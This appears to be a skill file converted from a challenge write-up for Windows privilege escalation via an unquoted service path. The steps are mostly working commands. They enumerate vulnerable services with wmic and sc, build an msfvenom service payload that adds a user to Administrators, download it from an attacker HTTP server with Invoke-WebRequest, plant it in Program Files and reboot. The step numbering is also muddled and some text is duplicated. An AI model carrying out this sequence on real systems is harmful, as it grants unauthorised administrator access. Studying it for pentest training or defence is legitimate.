---
id: challenge-windows-privesc-with-unquoted-service-path-9d34f5
name: windows privesc with unquoted service path
description: In target machine, find unquoted service path. Also query the configuration information for a service. For instance if the service path is "C:\Program Files\Development Files\Devservice Files\Service.exe", we can place the exploit to "C:\Program Files\Devservice.exe" by ignoring paths after a space.
category: pwn
triggers: [windows privesc with unquoted service path, general, unknown, windows, privesc, unquoted, service, path]
tools: []
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-exploit-notes-98c8a401cd9f
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# windows privesc with unquoted service path

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-98c8a401cd9f.json` (`TECH-8FE46B7B9943AF01`)
**Source validation:** `imported`

## When to use

- windows privesc with unquoted service path
- general
- Unknown

## Steps

### 1. Investigation

In target machine, find unquoted service path. Also query the configuration information for a service. For instance if the service path is "C:\Program Files\Development Files\Devservice Files\Service.exe", we can place the exploit to "C:\Program Files\Devservice.exe" by ignoring paths after a space.

```bash
wmic service get name,displayname,pathname,startmode | findstr /i "Auto" | findstr /i /v "C:\\Windows\\" | findstr /i /v """                                "
```

### 2. Investigation (command 2)

In target machine, find unquoted service path. Also query the configuration information for a service. For instance if the service path is "C:\Program Files\Development Files\Devservice Files\Service.exe", we can place the exploit to "C:\Program Files\Devservice.exe" by ignoring paths after a space.

```bash
sc qc "Development Service"
```

### 3. 1. Create a Payload

In local machine, create a payload using msvenom. Replace "victim-user" with the target user who we can access to.

```bash
msfvenom -p windows/exec CMD='net localgroup Administrators victim-user /add' -f exe-service -o Devservice.exe
```

### 4. 2. Place a Payload to Target Path

Now transfer the payload to target machine. Then place the payload to the path where we've found in investigation.

```bash
Invoke-WebRequest -Uri http://:8000/Devservice.exe -OutFile .\Devservice.exe
```

### 5. 2. Place a Payload to Target Path (command 2)

Now transfer the payload to target machine. Then place the payload to the path where we've found in investigation.

```bash
mv .\Devservice.exe '\Program Files\Development Files\'
```

### 6. 4. Restart Machine

Restart the target machine, then the victim user should have an administrator's privilege.

```bash
# Restart
shutdown /r /t 0
# or PowerShell's command
Restart-Computer
```

## Placeholders to review

`CMD`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
